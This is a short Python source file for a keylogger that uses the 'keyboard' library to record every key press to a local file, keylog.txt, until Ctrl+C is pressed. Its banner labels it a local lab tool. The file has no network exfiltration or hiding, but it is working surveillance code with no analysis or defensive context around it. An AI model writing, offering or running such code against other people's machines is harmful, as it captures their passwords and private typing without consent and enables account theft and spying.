# This is a simple keylogger that logs keystrokes to a file.

import keyboard
import time

LOG_PATH = "keylog.txt"

def keylog():
    print("LAB KEYLOGGER — local only. Ctrl+C to stop.")
    with open(LOG_PATH, "w") as f:
        while True:
            ev = keyboard.read_event()
            if ev.event_type == keyboard.KEY_DOWN:
                f.write(ev.name + "\n")
                f.flush()
            if keyboard.is_pressed("ctrl+c"):
                break

if __name__ == "__main__":
    try:
        keylog()
    except KeyboardInterrupt:
        print("\nstopped")